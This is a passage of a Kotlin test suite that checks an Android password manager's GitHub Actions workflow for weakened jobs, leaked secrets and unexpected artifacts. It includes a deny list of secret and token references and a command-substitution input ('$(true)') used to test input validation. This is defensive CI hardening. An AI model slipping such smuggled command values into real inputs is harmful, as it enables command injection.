    private val miriTests = listOf(
        "--test asignador", "--lib secreto", "--lib prim::kdf", "--lib borra", "--lib manejador", "--lib flujo", "--lib formato::sobre", "--lib pk::identidad",
        "--lib prim::contrasena", "--lib prim::resumen", "--lib boveda::", "--lib bloque::", "--lib pila", "--features prueba-campo --lib campo", "--features prueba-campo --lib secreto",
    )

    private fun miriProblems(y: String): List<String> {
        val problems = mutableListOf<String>()
        val job = lines(y).filter { it.first == "miri" }.map { it.second.trimEnd() }
        val rows = job.dropWhile { it != "        include:" }.drop(1).takeWhile { it.startsWith("          ") }
        val around = job.toMutableList().also { j -> val at = j.indexOf("        include:") + 1; repeat(rows.size) { j.removeAt(at) }; j.add(at, "ROWS") }
        if (around != miriJob) problems += "miri is not its lines: ${around - miriJob.toSet()}, without ${miriJob - around.toSet()}"
        if (rows.any { !Regex("""          - parte: [a-z]+|            tests: \|-|              --\S.*""").matches(it) }) problems += "rows: $rows"
        if (rows.count { "- parte: " in it } < 2 || rows.count { "- parte: " in it } != rows.count { it.endsWith("tests: |-") }) problems += "parts: $rows"
        // One filter cuts `boveda::` in two: what one half skips is what the other runs, whatever modules there are.
        val (half, other) = "--lib boveda:: -- --skip boveda::sesion" to "--lib boveda::sesion"
        val filters = rows.filter { it.startsWith("              ") }.map { it.trim() }
        val whole = if (half in filters && other in filters) filters - half - other + "--lib boveda::" else filters
        if (whole.sorted() != miriTests.sorted()) problems += "missing: ${miriTests - whole.toSet()}, extra: ${whole - miriTests.toSet()}"
        // nucleo no longer brings what only Miri used, and the emulators do not wait for it.
        for ((name, l) in lines(y)) {
            if (name != "miri" && Regex("""\bnightly\b|\bmiri\s+test\b""").containsMatchIn(l)) problems += "$name: ${l.trim()}"
            if (name != "firma" && Regex("""^    needs:.*\bmiri\b""").containsMatchIn(l)) problems += "$name waits for miri"
        }
        return problems
    }

    @Test fun miriRunsAllItsTestsInItsOwnJob() {
        assertEquals(emptyList<String>(), miriProblems(yaml))
        val at = yaml.indexOf("\n  miri:\n") + 1
        fun refused(from: String, to: String) {
            assertTrue(from, at > 0 && from in yaml.substring(at).split(Regex("""\n  [a-z0-9-]+:\n""")).first())
            assertTrue("$from -> $to", miriProblems(yaml.substring(0, at) + yaml.substring(at).replaceFirst(from, to)).isNotEmpty())
        }
        // A group less, one by one, and a whole row less.
        val filters = miriTests - "--lib boveda::" + "--lib boveda:: -- --skip boveda::sesion" + "--lib boveda::sesion"
        for (filter in filters) refused("              $filter\n", "")
        refused("          - parte: boveda\n            tests: |-\n              --lib boveda:: -- --skip boveda::sesion\n", "")
        refused("--skip boveda::sesion\n", "--skip boveda::\n")
        refused("              --lib boveda::sesion\n", "              --lib boveda::sesion::tests\n")
        // Its failure, ignored.
        val head = "    runs-on: ubuntu-26.04\n"
        for (more in listOf("    continue-on-error: true\n", "    if: github.event_name != 'push'\n", "    permissions:\n      contents: write\n", "    needs: [nucleo]\n")) refused(head, head + more)
        refused("        working-directory: nucleo\n", "        working-directory: nucleo\n        continue-on-error: true\n")
        refused("          set -o pipefail\n", "")
        refused("miri test --locked \$tests | tee", "miri test --locked \$tests || true | tee")
        refused("[1-9][0-9]* passed", "[0-9]* passed")
        refused("              exit 1\n", "")
        refused("nightly-2026-11-15 --profile", "nightly --profile")
        refused("PROPTEST_CASES=8", "PROPTEST_CASES=1")
        refused("    timeout-minutes: 45\n", "")
        refused("      fail-fast: false\n", "")
        val install = "          (cd nucleo && rustup toolchain install)\n"
        assertTrue(install in yaml)
        assertTrue(miriProblems(yaml.replaceFirst(install, "$install          rustup toolchain install nightly-2026-11-15\n")).isNotEmpty())
        assertTrue("    needs: [nucleo]\n" in yaml)
        assertTrue(miriProblems(yaml.replaceFirst("    needs: [nucleo]\n", "    needs: [nucleo, miri]\n")).isNotEmpty())
    }

    /**
     * 3.0, part 1, closing task 1.6 (R-D, R8-21): the emulator job runs only by hand and off main, on the APKs of build
     * (its copy signed with the public test key, never firma's) and prueba-abort, read-only, with no environment, no secret, no
     * step that hides a failure, nothing uploaded and no action but checkout and download-artifact. The same for the job of
     * the 16 KB image (R6-7), which needs only build's APK, and for the job of Google's image with Gboard, TalkBack and the
     * file picker (task S of 3.0) and the contract of the password field with a keyboard (task 0b.6), whose APK is
     * prueba-campo's. Refusing any other action, the cache's included, and any upload also keeps Google's image
     * out of Actions' cache and artifacts (O-6 of the Abogado for part 0 bis). The problems, or none.
     */
    private fun emulator(y: String): List<String> =
        emulatorJob(
            y, "emulador", "[build, prueba-abort]", listOf("Clavero-apk-prueba", "Clavero-prueba-abort"),
            listOf("alineacion.sh Clavero.apk", "arrancar.sh \"\$IMAGEN\"", "esperar.sh", "fa0-10.sh Clavero-prueba-abort.apk", "fa0-08.sh Clavero.apk"),
        ) + emulatorJob(y, "emulador-16k", "[build]", listOf("Clavero-apk-prueba"), listOf("arrancar.sh 16k", "esperar.sh", "fa0-08.sh Clavero.apk")) +
            emulatorJob(
                y, "emulador-campo", "[build, prueba-campo]", listOf("Clavero-apk-prueba", "Clavero-prueba-campo"),
                listOf("arrancar.sh \"\$IMAGEN\"", "esperar.sh", "campo-contrato.sh Clavero-prueba-campo.apk", "campo-pantalla.sh Clavero-prueba-campo.apk", "campo-gboard.sh Clavero-prueba-campo.apk", "campo-memoria.sh Clavero-prueba-campo.apk", "sonda-google.sh Clavero.apk"),
            ) +
            // R28-3: the move from the published 2.1.2, checked before the emulator starts, with the two apps installed.
            emulatorJob(
                y, "emulador-subida", "[build]", listOf("Clavero-apk-prueba"),
                listOf(
                    "apk-2.1.2.sh \"\$RUNNER_TEMP/publicado\"", "arrancar.sh google", "esperar.sh",
                    "subida.sh \"\$RUNNER_TEMP/publicado/publicado.apk\" Clavero.apk",
                ),
            ) + stepsThatGoOn(y) +
            // R37-3: row 18 over and over, and nothing of build's.
            emulatorJob(
                y, "emulador-fila-18", "[prueba-campo]", listOf("Clavero-prueba-campo"),
                listOf("arrancar.sh \"\$IMAGEN\"", "esperar.sh", "campo-contrato.sh Clavero-prueba-campo.apk \"\$VECES\""),
                "$offMain && inputs.fila_18 != ''",
            ) +
            // Part 3, task 3.4: the canary, with nothing of build's.
            emulatorJob(
                y, "emulador-canario", "[canario]", listOf("Clavero-canario"),
                listOf("arrancar.sh \"\$IMAGEN\"", "esperar.sh", "canario.sh Clavero-canario.apk 5", "pila.sh Clavero-canario.apk"),
            ) +
            // Part 3, task 3.6, step 2: the only one that uploads, and only if it is asked for.
            emulatorJob(
                y, "copias-2x", null, emptyList(), listOf("arrancar.sh \"\$IMAGEN\"", "esperar.sh", "copias-2x.sh \"\$VERSION\" . \"\$ROTA\""),
                "$offMain && inputs.copias_2x", "Copia-${'$'}{{ matrix.copia }}",
            ) + copiesOf2x(y) + inputOfRow18(y)

    /** Task 3.6: the published versions, each to the end, and the one step that uploads, whole: the copy and its sum, for three days. */
    private fun copiesOf2x(y: String): List<String> {
        val code = lines(y).filter { it.first == "copias-2x" }.map { it.second.trim() }
        val problems = mutableListOf<String>()
        // R81: the broken one is the 2.1.2's on Android 13, and only that one is asked to be broken.
        val rows = listOf(
            "- { copia: 2.1.2-android13, version: 2.1.2, imagen: aosp33, rota: rota }",
        )
        if (code.dropWhile { it != "include:" }.drop(1).takeWhile { it.startsWith("- {") } != rows) problems += "copias-2x, its rows"
        for (needed in listOf("fail-fast: false", "IMAGEN: ${'$'}{{ matrix.imagen }}", "VERSION: ${'$'}{{ matrix.version }}", "ROTA: ${'$'}{{ matrix.rota }}")) if (needed !in code) problems += "copias-2x without: $needed"
        if (code.count { it.startsWith("if:") || it.startsWith("- if:") } != 1) problems += "copias-2x, a step with if:"
        val upload = listOf(
            "with:", "name: Copia-${'$'}{{ matrix.copia }}", "path: |", "apk-${'$'}{{ matrix.copia }}.sgbak", "apk-${'$'}{{ matrix.copia }}.sgbak.sha256",
            "if-no-files-found: error", "retention-days: 3",
        )
        if (code.takeLast(upload.size) != upload) problems += "copias-2x uploads: ${code.takeLast(upload.size)}"
        return problems
    }

    /**
     * R37-3: the only input of a run by hand is empty unless someone fills it in, and it reaches nothing but the conditions of
     * those jobs and the environment of one step: never a command, nor a job that main asks for or that signs or publishes.
     */
    private fun inputOfRow18(y: String): List<String> {
        val problems = mutableListOf<String>()
        val on = y.substringAfter("\non:\n").substringBefore("\npermissions:").lines().filter { it.isNotBlank() && !it.trim().startsWith("#") }.dropWhile { it != "  workflow_dispatch:" }
        if (on.filter { "description:" !in it } != listOf("  workflow_dispatch:", "    inputs:", "      fila_18:", "        type: string", "        required: false", "        default: \"\"", "      copias_2x:", "        type: boolean", "        required: false", "        default: false")) problems += "the inputs: $on"
        val used = lines(y).filter { (_, l) -> "inputs" in l.substringBefore(" #") && l != "    inputs:" }.map { (job, l) -> job to l.trim() }.toSet()
        val expected = listOf("medidas-arm64", "prueba-abort", "emulador", "emulador-16k", "emulador-subida", "emulador-campo", "canario", "emulador-canario").map { it to "if: $wholeRun" } +
            listOf("copias-2x" to "if: $offMain && inputs.copias_2x", "emulador-fila-18" to "if: $offMain && inputs.fila_18 != ''", "emulador-fila-18" to "VECES: ${'$'}{{ inputs.fila_18 }}")
        if (used != expected.toSet()) problems += "the input is used in: ${used - expected.toSet()}, and not in ${expected.toSet() - used}"
        val row = lines(y).filter { it.first == "emulador-fila-18" }.map { it.second.trim() }
        // R39-6: Android 13, where the cause was, and Android 16, both to the end; and the whole pass in the two as well.
        for (job in listOf("emulador-fila-18", "emulador-campo")) for (needed in listOf("fail-fast: false", "imagen: [google33, google]", "IMAGEN: ${'$'}{{ matrix.imagen }}")) {
            if (lines(y).none { it.first == job && it.second.trim() == needed }) problems += "$job without: $needed"
        }
        // R34-4: FA0-10 and FA0-08 on the lowest Android of 3.0 and on the highest, both to the end; the 16 KB pages, only on that one.
        for (needed in listOf("fail-fast: false", "imagen: [4k33, 4k]", "IMAGEN: ${'$'}{{ matrix.imagen }}")) {
            // Task 3.4: the canary in the two as well.
            for (job in listOf("emulador", "emulador-canario")) if (lines(y).none { it.first == job && it.second.trim() == needed }) problems += "$job without: $needed"
        }
        if (lines(y).any { it.first == "emulador-16k" && "matrix" in it.second }) problems += "emulador-16k with a matrix"
        if (row.any { it.startsWith("- if:") } || lines(y).any { it.first == "emulador-fila-18" && it.second.startsWith("        if:") }) problems += "emulador-fila-18, a step with if:"
        return problems
    }

    /** The red of each rule of row 18, and that a number is asked for by the script itself. */
    @Test fun theRunOfRow18ChangesNothingElse() {
        assertEquals(emptyList<String>(), inputOfRow18(yaml))
        val campo = "    if: $wholeRun\n    needs: [build, prueba-campo]\n"
        for ((from, to) in listOf(
            "        default: \"\"\n" to "        default: \"30\"\n",
            "        default: false\n" to "        default: true\n",
            "        required: false\n" to "        required: true\n",
            "    inputs:\n" to "    inputs:\n      otra:\n        type: string\n",
            "campo-contrato.sh Clavero-prueba-campo.apk \"\$VECES\"" to "campo-contrato.sh Clavero-prueba-campo.apk ${'$'}{{ inputs.fila_18 }}",
            campo to campo.replace(" && inputs.fila_18 == ''", ""),
            "    needs: [prueba-campo]\n" to "    needs: [build, prueba-campo]\n",
            "      # One Android in red does not cut the other.\n      fail-fast: false\n" to "",
            "imagen: [google33, google]" to "imagen: [google]",
            "    if: $offMain && inputs.fila_18 != ''\n" to "    if: inputs.fila_18 != ''\n",
            "\n  jvm-check:\n" to "\n  jvm-check:\n    if: inputs.fila_18 == ''\n",
            "\n  nucleo:\n" to "\n  nucleo:\n    if: inputs.fila_18 == ''\n",
        )) {
            assertTrue(from, from in yaml)
            assertTrue(from, emulator(yaml.replaceFirst(from, to)).isNotEmpty())
        }
        // What is not a number from 1 to 300 ends before anything is installed, and an empty one is not the whole contract.
        for (bad in listOf("", "0", "301", "1000", "-1", "30 40", "3e1", "\$(true)", "x")) {
            val p = ProcessBuilder("bash", File(repo, "scripts/emulador/campo-contrato.sh").path, "no-existe.apk", bad).redirectErrorStream(true)
                .also { it.environment()["RUNNER_TEMP"] = File(System.getProperty("java.io.tmpdir")).path; it.environment()["ANDROID_HOME"] = "/no-existe" }.start()
            val said = p.inputStream.bufferedReader().readText()
            assertTrue("$bad: $said", p.waitFor() == 1 && "del 1 al 300" in said)
        }
    }

    /** What each step that uploads takes, whole: its `path:` and the lines of its block. */
    private fun uploads(y: String): List<List<String>> {
        val code = lines(y).map { it.second.trimEnd() }
        return code.indices.filter { "actions/upload-artifact@" in code[it] }.map { i ->
            val step = code.drop(i + 1).takeWhile { it.startsWith("        ") }
            val at = step.indexOfFirst { it.trim().startsWith("path:") }
            if (at < 0) emptyList() else listOf(step[at].trim()) + step.drop(at + 1).takeWhile { it.startsWith("            ") }.map { it.trim() }
        }
    }

    /**
     * O-2 of the Abogado (Robolectric): its images of Android are not given to anybody. An artifact takes one of these files, or
     * the archive of the sources; never a directory of a build nor a pattern. It looks at them by name: what a step puts inside one of these
     * files is not seen here. A new one is added here once it is known what it carries.
     */
    @Test fun theArtifactsAreTheseFilesAndNoOther() {
        val expected = listOf(
            listOf("path: |", "Clavero-sin-firmar.apk", "Clavero-sin-firmar.apk.sha256"), listOf("path: Clavero.apk"),
            listOf("path: ${'$'}{{ runner.temp }}/fuentes"), listOf("path: ${'$'}{{ runner.temp }}/otra-carpeta-para-compilar/Clavero-recompilado.apk"),
            listOf("path: ${'$'}{{ runner.temp }}/Clavero.apk"), listOf("path: Clavero-prueba-abort.apk"),
            listOf("path: |", "apk-${'$'}{{ matrix.copia }}.sgbak", "apk-${'$'}{{ matrix.copia }}.sgbak.sha256"), listOf("path: Clavero-prueba-campo.apk"),
            listOf("path: Clavero-canario.apk"),
        )
        assertEquals(expected, uploads(yaml))
        for ((from, to) in listOf(
            "          path: Clavero-prueba-campo.apk" to "          path: app/build",
            "          path: Clavero-prueba-campo.apk" to "          path: |\n            Clavero-prueba-campo.apk\n            app/build/robolectricSinRed",
            "            Clavero-sin-firmar.apk.sha256\n" to "            Clavero-sin-firmar.apk.sha256\n            ~/.gradle/caches\n",
        )) {
            assertTrue(from, from in yaml)
            assertNotEquals(to, expected, uploads(yaml.replace(from, to)))
        }
    }

    private val stepId = Regex("""^ {6}(?:- | {2})id: *["']?([A-Za-z0-9_-]+)["']? *$""")

    /**
     * Every `steps.X.` of a job, in a condition or not, has its step with `id: X` in the same job, and a condition has it before.
     * Without it GitHub gives an empty text: a condition is false, its step is skipped and the job stays green.
     */
    private fun stepsWithoutId(y: String): List<String> {
        val ids = mutableSetOf<Pair<String?, String>>()
        val code = lines(y)
        for ((job, l) in code) stepId.find(l)?.let { ids += job to it.groupValues[1] }
        val before = mutableSetOf<Pair<String?, String>>()
        return code.flatMap { (job, l) ->
            stepId.find(l)?.let { before += job to it.groupValues[1] }
            val known = if (Regex("""^\s*(?:- )?if:""").containsMatchIn(l)) before else ids
            Regex("""\bsteps(?:\.([A-Za-z0-9_-]+)|\[ *'([^']+)' *])""").findAll(l).map { it.groupValues[1] + it.groupValues[2] }
                .filter { job to it !in known }.map { "$job: steps.$it, and no step with that id" }.toList()
        }
    }

    @Test fun everyStepThatIsNamedHasItsId() {
        assertEquals(emptyList<String>(), stepsWithoutId(yaml))
        val ids = Regex("""(?m)^        id: .*\n""").findAll(yaml).map { it.range }.toList()
        assertTrue("$ids", ids.size >= 6)
        for (id in ids) assertTrue(yaml.substring(id), stepsWithoutId(yaml.removeRange(id)).isNotEmpty())
        // In another job, or after the condition, it is as if it were not there.
        val listo = "        id: listo\n"
        assertTrue(stepsWithoutId(yaml.replace(listo, "").replace("        id: arranque\n", "        id: arranque\n$listo")).isNotEmpty())
        assertTrue(stepsWithoutId(yaml.replace(listo, "").replace("  prueba-campo:\n", "      - run: true\n$listo  prueba-campo:\n")).isNotEmpty())
    }

    /**
     * Task 0b.7: in emulador-campo a red step does not hide what the next ones say, as one run costs an hour; the job is still
     * red. Only those four steps, only once the emulator is ready, and no other condition.
     */
    private fun stepsThatGoOn(y: String): List<String> {
        val code = lines(y).filter { it.first == "emulador-campo" }.map { it.second.trimEnd() }
        val found = code.withIndex().filter { it.value.startsWith("        if:") }.map { (i, line) -> line.trim() to code.drop(i).firstOrNull { "run:" in it }?.trim() }
        val expected = listOf("campo-pantalla.sh Clavero-prueba-campo.apk", "campo-gboard.sh Clavero-prueba-campo.apk", "campo-memoria.sh Clavero-prueba-campo.apk", "sonda-google.sh Clavero.apk")
            .map { "if: ${'$'}{{ !cancelled() && steps.listo.outcome == 'success' }}" to "run: bash scripts/emulador/$it" }
        return if (found == expected) emptyList() else listOf("emulador-campo, conditions: $found")
    }

    private fun emulatorJob(y: String, job: String, needs: String?, downloads: List<String>, expected: List<String>, condition: String = wholeRun, uploads: String? = null): List<String> {
        val code = lines(y).filter { it.first == job }.map { it.second.trimEnd() }
        if (code.isEmpty()) return listOf("no $job job")
        val problems = mutableListOf<String>()
        fun alone(key: String, expected: String?) {
            val found = code.filter { it.startsWith("    $key:") }.map { it.trim() }
            if (found != listOfNotNull(expected).map { "$key: $it" }) problems += "$key: $found"
        }
        alone("if", condition)
        alone("needs", needs)
        alone("runs-on", "ubuntu-latest")
        val at = code.indexOf("    permissions:")
        if (at < 0 || code.drop(at + 1).takeWhile { it.startsWith("      ") }.map { it.trim() } != listOf("contents: read")) problems += "permissions"
        if (code.none { it.startsWith("    timeout-minutes:") }) problems += "no time limit"
        for (bad in listOf("environment:", "secrets.", "github.token", "continue-on-error", "|| true", "SEGURIDAD_", "always()") + if (uploads == null) listOf("upload-artifact") else emptyList()) {
            if (code.any { bad in it }) problems += "the job has $bad"
        }
        val uses = code.mapNotNull { Regex("""uses:\s*([^@\s]+)@""").find(it)?.groupValues?.get(1) }
        if (uses != listOf("actions/checkout") + downloads.map { "actions/download-artifact" } + listOfNotNull(uploads).map { "actions/upload-artifact" }) problems += "uses: $uses"
        val names = code.filter { it.startsWith("          name: ") }.map { it.trim().removePrefix("name: ") }
        if (names != downloads + listOfNotNull(uploads)) problems += "downloads: $names"
        val runs = code.map { it.trim() }.filter { it.startsWith("run:") }
        if (runs != listOf(jdkStep.last()) + expected.map { "run: bash scripts/emulador/$it" }) problems += "runs: $runs"
        return problems
    }

    /**
     * The review of task 0b.3 (H-3 and H-4): steps whose every line counts, by job. In nucleo, the loop that proves that
     * comprobar-so.sh refuses each test feature; in build, comprobar-so.sh on the .so of the APK; in prueba-campo, all that runs
     * after the installation. As [nucleoSteps]: no line more (an `if:`, an `exit 0`) and none less.
     */
    private val fixedSteps: Map<String, Map<String, List<String>>> = mapOf(
        "nucleo" to mapOf(
            "The check catches a test feature in a release .so" to """
                working-directory: nucleo
                run: |
                export CARGO_TARGET_X86_64_LINUX_ANDROID_RUSTFLAGS="@NUCLEO_RUSTFLAGS"
                for feature in test-rng:CLAVERO_FEATURE_TEST_RNG canario:CLAVERO_FEATURE_CANARIO prueba-abort:CLAVERO_FEATURE_PRUEBA_ABORT prueba-campo:CLAVERO_FEATURE_PRUEBA_CAMPO; do
                nombre="@{feature%%:*}" marca="@{feature##*:}"
                cargo ndk --platform 33 -t x86_64 -o "@RUNNER_TEMP/marcador-@nombre" build --release --locked --features "@nombre" --target-dir "target/marcador-@nombre"
                if salida="@(bash ../scripts/nucleo/comprobar-so.sh "@RUNNER_TEMP/marcador-@nombre/x86_64/libclavero_nucleo.so" 2>&1)"; then
                echo "::error::comprobar-so.sh ha aceptado una .so de release con @nombre."
                exit 1
                fi
                if ! grep -q "carries @marca" <<< "@salida"; then
                echo "::error::comprobar-so.sh ha rechazado la .so con @nombre, pero no por su marcador: @salida"
                exit 1
                fi
                case "@nombre" in
                test-rng) entradas="probarJsonLeer probarJsonArchivo probarReglas" ;;
                prueba-abort) entradas="probarAzar" ;;
                *) entradas="" ;;
                esac
                for entrada in @entradas; do
                if ! grep -q "has the test entry @entrada:" <<< "@salida"; then
                echo "::error::comprobar-so.sh no ha visto @entrada en la .so con @nombre: @salida"
                exit 1
                fi
                done
                echo "comprobar-so.sh rechaza la .so con @nombre por su marcador, como debe."
                done
            """,
        ),
        "build" to mapOf(
            "Check the core's .so in the APK" to """
                run: |
                rm -rf "@RUNNER_TEMP/so" && mkdir -p "@RUNNER_TEMP/so"
                unzip -q -o app/build/outputs/apk/release/app-release-unsigned.apk 'lib/*/libclavero_nucleo.so' -d "@RUNNER_TEMP/so"
                abis="@(ls "@RUNNER_TEMP/so/lib" | sort | tr '\n' ' ')"
                if [ "@abis" != "arm64-v8a armeabi-v7a x86_64 " ]; then
                echo "::error::El APK lleva el núcleo para: @abis (tienen que ser arm64-v8a, armeabi-v7a y x86_64)."
                exit 1
                fi
                for so in "@RUNNER_TEMP"/so/lib/*/libclavero_nucleo.so; do bash scripts/nucleo/comprobar-so.sh "@so"; done
                contenido="@(unzip -l app/build/outputs/apk/release/app-release-unsigned.apk)"
                if ! grep -q ' lib/x86/' <<< "@contenido"; then
                echo "::error::El APK ya no lleva lib/x86/: un móvil x86 de 32 bits no podrá instalarlo (Ruling de la tarea 0.6)."
                exit 1
                fi
            """,
            "The .text of the .so in the APK" to sumOfTheText("@RUNNER_TEMP/so/lib"),
            "No code of the test field in the APK" to """
                run: bash scripts/comprobar-dex.sh app/build/outputs/apk/release/app-release-unsigned.apk app/build/outputs/mapping/release/mapping.txt
            """,
            // Task P.5: what is checked is the APK without a signature, the one that is published but for the signature.
            "Build the release APK, unsigned" to """
                run: ./gradlew :app:assembleRelease --no-daemon
            """,
            "Check the merged manifest" to """
                run: bash scripts/check-manifest.sh --release app/build/outputs/apk/release/app-release-unsigned.apk
            """,
            "The unsigned APK and its SHA-256" to """
                id: sin-firmar
                run: |
                cp app/build/outputs/apk/release/app-release-unsigned.apk Clavero-sin-firmar.apk
                sha256sum Clavero-sin-firmar.apk | tee Clavero-sin-firmar.apk.sha256
                suma="@(cut -d ' ' -f 1 Clavero-sin-firmar.apk.sha256)"
                echo "sha256=@suma" >> "@GITHUB_OUTPUT"
                {
                echo "### APK sin firmar"
                echo
                echo "SHA-256 de \`Clavero-sin-firmar.apk\`: \`@suma\`"
                } >> "@GITHUB_STEP_SUMMARY"
            """,
            "A copy signed with the public test key, for the emulators" to """
                run: |
                CLAVE_BASE64="@(base64 -w 0 app/debug.keystore)" CLAVE_ALMACEN=android CLAVE_ALIAS=androiddebugkey CLAVE_ENTRADA=android \
                bash scripts/publicar/firmar.sh Clavero-sin-firmar.apk Clavero.apk
                python3 -I scripts/publicar/comprobar-firma.py --sin-firmar Clavero-sin-firmar.apk --firmado Clavero.apk \
                --huella C0014DF66F103A436485115FE0880512C9F05DB39E0E3A94D659997EE9411834
                {
                echo
                echo "\`Clavero-apk-prueba\` lleva la **clave de prueba pública**: no distribuyas ese APK."
                } >> "@GITHUB_STEP_SUMMARY"
            """,
        ),
        "prueba-campo" to mapOf(
            "Check the Gradle wrapper (see the build job)" to """
                run: echo "621008afc4f5d59357fcf06ffa644dd5aade5e091bdc363742710445f73cdaf8  gradle/wrapper/gradle-wrapper.jar" | sha256sum --check --strict
            """,
            "Test the bridge and the rules of the field" to """
                run: ./gradlew :app:testPruebaCampoUnitTest --tests 'app.seguridad.pruebacampo.*' --no-daemon
            """,
            "Build the test app" to """
                run: ./gradlew :app:assemblePruebaCampo --no-daemon
            """,
            "Check the test app" to """
                run: |
                set -o pipefail
                apk=app/build/outputs/apk/pruebaCampo/app-pruebaCampo.apk
                build_tools="@ANDROID_HOME/build-tools/37.0.0"
                badging="@("@build_tools/aapt2" dump badging "@apk")"
                if ! grep -q "^package: name='io.github.egt17baa.clavero.pruebacampo'" <<< "@badging"; then
                echo "::error::La app de prueba no tiene el paquete io.github.egt17baa.clavero.pruebacampo."
                exit 1
                fi
                if grep -q '^application-debuggable' <<< "@badging"; then
                echo "::error::La app de prueba es debuggable: no se probaría como en un móvil normal."
                exit 1
                fi
                bash scripts/check-manifest.sh "@apk"
                if salida="@(bash scripts/check-manifest.sh --release "@apk" 2>&1)" || ! grep -q "variante de prueba pruebaCampo" <<< "@salida"; then
                echo "::error::check-manifest.sh --release no ha rechazado la app de prueba, o no por ser la de prueba: @salida"
                exit 1
                fi
                if salida="@(bash scripts/comprobar-dex.sh "@apk" 2>&1)" || ! grep -q "lleva código de la variante de prueba pruebaCampo" <<< "@salida"; then
                echo "::error::comprobar-dex.sh no ha visto el código de prueba en la app de prueba: @salida"
                exit 1
                fi
                certs="@("@build_tools/apksigner" verify --print-certs "@apk")"
                fp="@(grep -m 1 'certificate SHA-256 digest' <<< "@certs" | awk '{print toupper(@NF)}')"
                if [ "@fp" != "C0014DF66F103A436485115FE0880512C9F05DB39E0E3A94D659997EE9411834" ]; then
                echo "::error::La app de prueba no está firmada con la clave pública de depuración (@fp)."
                exit 1
                fi
                rm -rf "@RUNNER_TEMP/pc" && mkdir -p "@RUNNER_TEMP/pc"
                unzip -q -o "@apk" 'lib/*/libclavero_nucleo.so' -d "@RUNNER_TEMP/pc"
                for abi in arm64-v8a armeabi-v7a x86_64; do
                so="@RUNNER_TEMP/pc/lib/@abi/libclavero_nucleo.so"
                if salida="@(bash scripts/nucleo/comprobar-so.sh "@so" 2>&1)" || ! grep -q "carries CLAVERO_FEATURE_PRUEBA_CAMPO" <<< "@salida"; then
                echo "::error::La .so de @abi de la app de prueba no lleva prueba-campo: @salida"
                exit 1
                fi
                done
                cp "@apk" Clavero-prueba-campo.apk
                {
                echo "### App de prueba del campo de contraseña"
                echo
                echo "\`Clavero-prueba-campo.apk\`: solo para las pruebas en el emulador (docs/superpowers/plans/2026-12-22-clavero-3.0-parte-0-bis.md). **No se publica.**"
                } >> "@GITHUB_STEP_SUMMARY"
            """,
        ),
        "canario" to mapOf(
            "Check the Gradle wrapper (see the build job)" to """
                run: echo "621008afc4f5d59357fcf06ffa644dd5aade5e091bdc363742710445f73cdaf8  gradle/wrapper/gradle-wrapper.jar" | sha256sum --check --strict
            """,
            "Test the rules of the canary" to """
                run: ./gradlew :app:testCanarioUnitTest --tests 'app.seguridad.canario.*' --no-daemon
            """,
            "Build the test app" to """
                run: ./gradlew :app:assembleCanario --no-daemon
            """,
            "Check the test app" to """
                run: |
                set -o pipefail
                apk=app/build/outputs/apk/canario/app-canario.apk
                build_tools="@ANDROID_HOME/build-tools/37.0.0"
                badging="@("@build_tools/aapt2" dump badging "@apk")"
                if ! grep -q "^package: name='io.github.egt17baa.clavero.canario'" <<< "@badging"; then
                echo "::error::La app de prueba no tiene el paquete io.github.egt17baa.clavero.canario."
                exit 1
                fi
                if grep -q '^application-debuggable' <<< "@badging"; then
                echo "::error::La app de prueba es debuggable: no se mediría como en un móvil normal."
                exit 1
                fi
                bash scripts/check-manifest.sh "@apk"
                if salida="@(bash scripts/check-manifest.sh --release "@apk" 2>&1)" || ! grep -q "variante de prueba canario" <<< "@salida"; then
                echo "::error::check-manifest.sh --release no ha rechazado la app de prueba, o no por ser la de prueba: @salida"
                exit 1
                fi
                if salida="@(bash scripts/comprobar-dex.sh "@apk" 2>&1)" || ! grep -q "lleva código de la variante de prueba canario" <<< "@salida"; then
                echo "::error::comprobar-dex.sh no ha visto el código de prueba en la app de prueba: @salida"
                exit 1
                fi
                certs="@("@build_tools/apksigner" verify --print-certs "@apk")"
                fp="@(grep -m 1 'certificate SHA-256 digest' <<< "@certs" | awk '{print toupper(@NF)}')"
                if [ "@fp" != "C0014DF66F103A436485115FE0880512C9F05DB39E0E3A94D659997EE9411834" ]; then
                echo "::error::La app de prueba no está firmada con la clave pública de depuración (@fp)."
                exit 1
                fi
                rm -rf "@RUNNER_TEMP/ca" && mkdir -p "@RUNNER_TEMP/ca"
                unzip -q -o "@apk" 'lib/*/libclavero_nucleo.so' -d "@RUNNER_TEMP/ca"
                for abi in arm64-v8a armeabi-v7a x86_64; do
                so="@RUNNER_TEMP/ca/lib/@abi/libclavero_nucleo.so"
                if salida="@(bash scripts/nucleo/comprobar-so.sh "@so" 2>&1)" || ! grep -q "carries CLAVERO_FEATURE_CANARIO" <<< "@salida"; then
                echo "::error::La .so de @abi de la app de prueba no lleva canario: @salida"
                exit 1
                fi
                done
                cp "@apk" Clavero-canario.apk
                {
                echo "### App de prueba del canario"
                echo
                echo "\`Clavero-canario.apk\`: solo para las pruebas en el emulador (docs/superpowers/plans/2026-12-24-clavero-3.0-parte-3.md). **No se publica.**"
                } >> "@GITHUB_STEP_SUMMARY"
            """,
        ),
    ).mapValues { (_, steps) -> steps.mapValues { (_, s) -> s.replace('@', '$').lines().map { it.trim() }.filter { it.isNotEmpty() } } }

    private fun fixedStepProblems(y: String): List<String> = fixedSteps.flatMap { (job, steps) ->
        steps.mapNotNull { (name, expected) ->
            val found = step(y, job, name)?.drop(1)?.map { it.trim() }?.filter { it.isNotEmpty() }
            if (found == expected) null else "$job, «$name»: $found"
        }
    }

    @Test fun theStepsThatKeepTheTestCodeOutAreWhole() {
        assertEquals(emptyList<String>(), fixedStepProblems(yaml))
        /** The file with the first [from] after the start of [job] changed. */
        fun altered(job: String, from: String, to: String): String {
            val at = yaml.indexOf("\n  $job:\n")
            assertTrue("$job: $from", at >= 0 && yaml.indexOf(from, at) >= 0)
            return yaml.substring(0, at) + yaml.substring(at).replaceFirst(from, to)
        }
        val accepted = "ha aceptado una .so de release con \$nombre.\"\n              exit 1\n"
        val noFeature = "no lleva prueba-campo: \$salida\"\n              exit 1\n"
        for ((job, from, to) in listOf(
            Triple("prueba-campo", "        run: ./gradlew :app:testPrueba", "        if: false\n        run: ./gradlew :app:testPrueba"),
            Triple("prueba-campo", "      - name: Check the test app\n", "      - name: Check the test app\n        if: false\n"),
            Triple("prueba-campo", "          set -o pipefail\n          apk=", "          exit 0\n          apk="),
            Triple("prueba-campo", noFeature, noFeature.replace("exit 1", "exit 0")),
            Triple("prueba-campo", "          cp \"\$apk\" Clavero", "          cp Clavero.apk Clavero"),
